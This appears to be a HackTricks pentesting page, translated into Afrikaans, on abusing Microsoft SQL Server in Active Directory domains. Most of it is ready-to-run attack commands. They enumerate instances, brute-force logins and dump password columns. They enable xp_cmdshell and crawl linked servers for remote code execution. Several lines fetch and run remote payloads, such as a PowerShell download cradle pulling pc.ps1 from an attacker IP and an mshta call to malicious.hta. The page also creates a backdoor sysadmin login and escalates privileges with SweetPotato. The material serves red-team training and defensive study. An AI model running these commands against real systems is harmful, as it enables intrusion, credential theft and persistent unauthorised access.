# <span class="translation-source-anchor" id="mssql-ad-abuse"></span>MSSQL AD-misbruik

{{#include ../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="mssql-enumeration--discovery"></span>**MSSQL-enumerasie / ontdekking**

### Python

Die [MSSQLPwner](https://github.com/ScorpionesLabs/MSSqlPwner)-nutsding is op Impacket gebaseer. Dit ondersteun verifikasie met Kerberos-kaartjies en aanvalle deur gekoppelde bedienerkettings.<sup>[[1]](#references)</sup>

<figure><img src="https://raw.githubusercontent.com/ScorpionesLabs/MSSqlPwner/main/assets/interractive.png"></figure>
  
```shell
# Interactive mode
mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth interactive

# Interactive mode with 2 depth level of impersonations

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -max-impersonation-depth 2 interactive

# Executing custom assembly on the current server with windows authentication and executing hostname command

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth custom-asm hostname

# Executing custom assembly on the current server with windows authentication and executing hostname command on the SRV01 linked server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 custom-asm hostname

# Executing the hostname command using stored procedures on the linked SRV01 server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 exec hostname

# Executing the hostname command using stored procedures on the linked SRV01 server with sp_oacreate method

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 exec "cmd /c mshta http://192.168.45.250/malicious.hta" -command-execution-method sp_oacreate

# Issuing NTLM relay attack on the SRV01 server

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-name SRV01 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on chain ID 2e9a3696-d8c2-4edd-9bcc-2908414eeb25

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -chain-id 2e9a3696-d8c2-4edd-9bcc-2908414eeb25 ntlm-relay 192.168.45.250

# Issuing NTLM relay attack on the local server with custom command

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth ntlm-relay 192.168.45.250

# Executing direct query

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth direct-query "SELECT CURRENT_USER"

# Retrieving password from the linked server DC01

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-server DC01 retrive-password

# Execute code using custom assembly on the linked server DC01

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth -link-server DC01 inject-custom-asm SqlInject.dll

# Bruteforce using tickets, hashes, and passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using hashes, and passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt -pl passwords.txt

# Bruteforce using tickets against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -tl tickets.txt -ul users.txt

# Bruteforce using passwords against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -pl passwords.txt

# Bruteforce using hashes against the hosts listed on the hosts.txt

mssqlpwner hosts.txt brute -ul users.txt -hl hashes.txt

```

### <span class="translation-source-anchor" id="enumerating-from-the-network-without-domain-session"></span>Enumerasie vanaf die netwerk sonder ’n domeinsessie

```

# Interactive mode

mssqlpwner corp.com/user:lab@192.168.1.65 -windows-auth interactive

```

---
### PowerShell

Die PowerShell-module [PowerUpSQL](https://github.com/NetSPI/PowerUpSQL) bied funksies vir ontdekking, ouditering en uitbuiting in SQL Server-omgewings.<sup>[[2]](#references)</sup>

```bash
Import-Module .\PowerupSQL.psd1
```

### <span class="translation-source-anchor" id="enumerating-from-the-network-without-domain-session-1"></span>Enumerasie vanaf die netwerk sonder ’n domeinsessie

```bash
# Get local MSSQL instance (if any)
Get-SQLInstanceLocal
Get-SQLInstanceLocal | Get-SQLServerInfo

#If you don't have an AD account, you can try to find MSSQL instances by scanning via UDP
#First, you will need a list of hosts to scan
Get-Content c:\temp\computers.txt | Get-SQLInstanceScanUDP –Verbose –Threads 10

#If you have some valid credentials and you have discovered valid MSSQL hosts you can try to login into them
#The discovered MSSQL servers must be on the file: C:\temp\instances.txt
Get-SQLInstanceFile -FilePath C:\temp\instances.txt | Get-SQLConnectionTest -Verbose -Username test -Password test
```

### <span class="translation-source-anchor" id="enumerating-from-inside-the-domain"></span>Enumerasie van binne die domein

```bash
# Get local MSSQL instance (if any)
Get-SQLInstanceLocal
Get-SQLInstanceLocal | Get-SQLServerInfo

#Get info about valid MSQL instances running in domain
#This looks for SPNs that starts with MSSQL (not always is a MSSQL running instance)
Get-SQLInstanceDomain | Get-SQLServerinfo -Verbose

# Try dictionary attack to login
Invoke-SQLAuditWeakLoginPw

# Search SPNs of common software and try the default creds
Get-SQLServerDefaultLoginPw 

#Test connections with each one
Get-SQLInstanceDomain | Get-SQLConnectionTestThreaded -verbose

#Try to connect and obtain info from each MSSQL server (also useful to check connectivity)
Get-SQLInstanceDomain | Get-SQLServerInfo -Verbose

# Get DBs, test connections and get info in one line
Get-SQLInstanceDomain | Get-SQLConnectionTest | ? { $_.Status -eq "Accessible" } | Get-SQLServerInfo
```

## <span class="translation-source-anchor" id="mssql-basic-abuse"></span>Basiese MSSQL-misbruik

### <span class="translation-source-anchor" id="access-db"></span>Toegangsdatabasis

```bash
# List databases
Get-SQLInstanceDomain | Get-SQLDatabase

# List tables in a DB you can read
Get-SQLInstanceDomain | Get-SQLTable -DatabaseName DBName

# List columns in a table
Get-SQLInstanceDomain | Get-SQLColumn -DatabaseName DBName -TableName TableName

# Get some sample data from a column in a table (columns username & password in the example)
Get-SQLInstanceDomain | Get-SQLColumnSampleData -Keywords "username,password" -Verbose -SampleSize 10

#Perform a SQL query
Get-SQLQuery -Instance "sql.domain.io,1433" -Query "select @@servername"

#Dump an instance (a lot of CSVs are generated in the current directory)
Invoke-SQLDumpInfo -Verbose -Instance "dcorp-mssql"

# Search keywords in columns trying to access the MSSQL DBs
## This won't use trusted SQL links
Get-SQLInstanceDomain | Get-SQLConnectionTest | ? { $_.Status -eq "Accessible" } | Get-SQLColumnSampleDataThreaded -Keywords "password" -SampleSize 5 | select instance, database, column, sample | ft -autosize
```

### MSSQL RCE

Dit kan ook moontlik wees om **opdragte uit te voer** op die MSSQL-gasheer deur middel van `xp_cmdshell`.<sup>[[5]](#references)</sup>

```bash
Invoke-SQLOSCmd -Instance "srv.sub.domain.local,1433" -Command "whoami" -RawResults
# Invoke-SQLOSCmd automatically checks if xp_cmdshell is enable and enables it if necessary
```

Kyk op die bladsy waarna in die **volgende afdeling verwys word om dit handmatig te doen.**

### <span class="translation-source-anchor" id="mssql-basic-hacking-tricks"></span>Basiese MSSQL-inbraaktruuks


{{#ref}}
../../network-services-pentesting/pentesting-mssql-microsoft-sql-server/
{{#endref}}

## <span class="translation-source-anchor" id="mssql-trusted-links"></span>MSSQL-vertroude skakels

As een MSSQL-instansie ’n ander een vertrou deur ’n gekoppelde bediener-konfigurasie, kan ’n gebruiker met voldoende toestemmings **daardie vertrouensverhouding gebruik om navrae op die ander instansie uit te voer**. Hierdie skakels kan geketting word, wat moontlik toegang bied tot ’n verkeerd opgestelde bediener waarop die gebruiker opdragte kan uitvoer.<sup>[[3]](#references)</sup>

**Die skakels tussen databasisse werk selfs oor woudtrustverhoudings heen.**

### <span class="translation-source-anchor" id="powershell-abuse"></span>PowerShell-misbruik

```bash
#Look for MSSQL links from an accessible instance
Get-SQLServerLink -Instance dcorp-mssql -Verbose #Check for DatabaseLinkId > 0

#Crawl trusted links, starting from the given one (the user being used by the MSSQL instance is also specified)
Get-SQLServerLinkCrawl -Instance mssql-srv.domain.local -Verbose

#If you are sysadmin in some trusted link you can enable xp_cmdshell with:
Get-SQLServerLinkCrawl -instance "<INSTANCE1>" -verbose -Query 'EXECUTE(''sp_configure ''''xp_cmdshell'''',1;reconfigure;'') AT "<INSTANCE2>"'

#Execute a query in all linked instances (try to execute commands), output should be in CustomQuery field
Get-SQLServerLinkCrawl -Instance mssql-srv.domain.local -Query "exec master..xp_cmdshell 'whoami'"

#Obtain a shell
Get-SQLServerLinkCrawl -Instance dcorp-mssql  -Query 'exec master..xp_cmdshell "powershell iex (New-Object Net.WebClient).DownloadString(''http://172.16.100.114:8080/pc.ps1'')"'

#Check for possible vulnerabilities on an instance where you have access
Invoke-SQLAudit -Verbose -Instance "dcorp-mssql.dollarcorp.moneycorp.local"

#Try to escalate privileges on an instance
Invoke-SQLEscalatePriv –Verbose –Instance "SQLServer1\Instance1"

#Manual trusted-link query
Get-SQLQuery -Instance "sql.domain.io,1433" -Query "select * from openquery(""sql2.domain.io"", 'select * from information_schema.tables')"
## Enable xp_cmdshell and check it
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'SELECT * FROM OPENQUERY("sql2.domain.io", ''SELECT * FROM sys.configurations WHERE name = ''''xp_cmdshell'''''');'
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'EXEC(''sp_configure ''''show advanced options'''', 1; reconfigure;'') AT [sql.rto.external]'
Get-SQLQuery -Instance "sql.domain.io,1433" -Query 'EXEC(''sp_configure ''''xp_cmdshell'''', 1; reconfigure;'') AT [sql.rto.external]'
## If you see the results of @@selectname, it worked
Get-SQLQuery -Instance "sql.rto.local,1433" -Query 'SELECT * FROM OPENQUERY("sql.rto.external", ''select @@servername; exec xp_cmdshell ''''powershell whoami'''''');'
```

Nog ’n nutsding wat gebruik kan word, is [**SharpSQLPwn**](https://github.com/lefayjey/SharpSQLPwn):<sup>[[6]](#references)</sup>

```bash
SharpSQLPwn.exe /modules:LIC /linkedsql:<fqdn of SQL to exeecute cmd in> /cmd:whoami /impuser:sa
# Cobalt Strike
inject-assembly 4704 ../SharpCollection/SharpSQLPwn.exe /modules:LIC /linkedsql:<fqdn of SQL to exeecute cmd in> /cmd:whoami /impuser:sa
```

### Metasploit

Jy kan maklik met Metasploit vir vertroude skakels nagaan.

```bash
#Set username, password, windows auth (if using AD), IP...
msf> use exploit/windows/mssql/mssql_linkcrawler
[msf> set DEPLOY true] #Set DEPLOY to true if you want to abuse the privileges to obtain a meterpreter session
```

Metasploit probeer slegs die `OPENQUERY()`-funksie misbruik. As die uitvoering van opdragte deur middel van `OPENQUERY()` misluk, probeer die `EXECUTE`-metode **handmatig**, soos hieronder beskryf.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="manual---openquery"></span>Handleiding - Openquery()

Van **Linux** af kan jy ’n MSSQL-konsole-dop verkry met **sqsh** en **mssqlclient.py.**

Vanaf **Windows** kan jy ook die skakels vind en opdragte met die hand uitvoer deur ’n **MSSQL-kliënt soos** [**HeidiSQL**](https://www.heidisql.com) te gebruik.<sup>[[7]](#references)</sup>

_Meld aan met Windows-verifikasie:_

![Metasploit - Handleiding - Openquery(): Meld aan met Windows-verifikasie](<../../images/image (808).png>)

#### <span class="translation-source-anchor" id="find-trustable-links"></span>Vind vertroude skakels

```sql
select * from master..sysservers;
EXEC sp_linkedservers;
```

![Handleiding - Openquery() - Vind vertroude skakels: EXEC sp linkedservers;](<../../images/image (716).png>)

#### <span class="translation-source-anchor" id="execute-queries-in-trustable-link"></span>Voer navrae in ’n vertroude skakel uit

Voer navrae deur die skakel uit (voorbeeld: vind meer skakels in die nuut toeganklike instansie):

```sql
select * from openquery("dcorp-sql1", 'select * from master..sysservers')
```

> [!WARNING]
> Let op waar dubbele en enkele aanhalingstekens gebruik word; dit is belangrik om hulle so te gebruik.

![Vind vertroude skakels - Voer navrae in ’n vertroude skakel uit: Let op waar dubbele en enkele aanhalingstekens gebruik word; dit is belangrik om hulle so te gebruik](<../../images/image (643).png>)

Jy kan hierdie kettings van vertroude skakels verder met die hand deurkruis.

```sql
# First level RCE
SELECT * FROM OPENQUERY("<computer>", 'select @@servername; exec xp_cmdshell ''powershell -w hidden -enc blah''')

# Second level RCE
SELECT * FROM OPENQUERY("<computer1>", 'select * from openquery("<computer2>", ''select @@servername; exec xp_cmdshell ''''powershell -enc blah'''''')')
```

As jy nie aksies soos `exec xp_cmdshell` deur `OPENQUERY()` kan uitvoer nie, probeer die `EXECUTE`-metode.

### <span class="translation-source-anchor" id="manual---execute"></span>Handleiding - EXECUTE

Jy kan vertroude skakels ook met `EXECUTE` misbruik:

```bash
#Create user and give admin privileges
EXECUTE('EXECUTE(''CREATE LOGIN hacker WITH PASSWORD = ''''P@ssword123.'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
EXECUTE('EXECUTE(''sp_addsrvrolemember ''''hacker'''' , ''''sysadmin'''' '') AT "DOMINIO\SERVER1"') AT "DOMINIO\SERVER2"
```

## <span class="translation-source-anchor" id="local-privilege-escalation"></span>Plaaslike voorregte-eskalasie

Die **MSSQL-diensrekening** het dikwels die gebruikersreg **`SeImpersonatePrivilege`** , wat die rekening toelaat om ná verifikasie ’n kliënt na te boots.

’n Strategie waarmee baie outeurs vorendag gekom het, is om ’n SYSTEM-diens te dwing om te verifieer by ’n skelm diens of ’n tussenpersoondiens wat deur die aanvaller geskep is. Hierdie skelm diens kan dan die SYSTEM-diens naboots terwyl dit probeer verifieer.

[SweetPotato](https://github.com/CCob/SweetPotato) versamel verskeie van hierdie tegnieke en kan deur Beacon se `execute-assembly`-opdrag uitgevoer word.<sup>[[8]](#references)</sup>



### <span class="translation-source-anchor" id="sccm-management-point-ntlm-relay-osd-secret-extraction"></span>SCCM-bestuurspunt-NTLM-aflos (onttrekking van OSD-geheime)
Kyk hoe SCCM se verstek-SQL-rolle vir **bestuurspunte** misbruik kan word om Netwerktoegangrekening- en Taakvolgorde-geheime direk uit die werfdatabasis te stort:

{{#ref}}
sccm-management-point-relay-sql-policy-secrets.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Verwysings

- [1] [ScorpionesLabs – MSSqlPwner](https://github.com/ScorpionesLabs/MSSqlPwner)
- [2] [NetSPI – PowerUpSQL](https://github.com/NetSPI/PowerUpSQL)
- [3] [Microsoft Learn – Gekoppelde bedieners (Databasisenjin)](https://learn.microsoft.com/en-us/sql/relational-databases/linked-servers/linked-servers-database-engine?view=sql-server-ver17)
- [4] [Microsoft Leer – OPENQUERY](https://learn.microsoft.com/en-us/sql/t-sql/functions/openquery-transact-sql?view=sql-server-ver17)
- [5] [Microsoft Learn – xp_cmdshell-bedieneropstellingsopsie](https://learn.microsoft.com/en-us/sql/database-engine/configure-windows/xp-cmdshell-server-configuration-option?view=sql-server-ver17)
- [6] [lefayjey – SharpSQLPwn](https://github.com/lefayjey/SharpSQLPwn)
- [7] [HeidiSQL](https://www.heidisql.com)
- [8] [CCob – SweetPotato](https://github.com/CCob/SweetPotato)

{{#include ../../banners/hacktricks-training.md}}
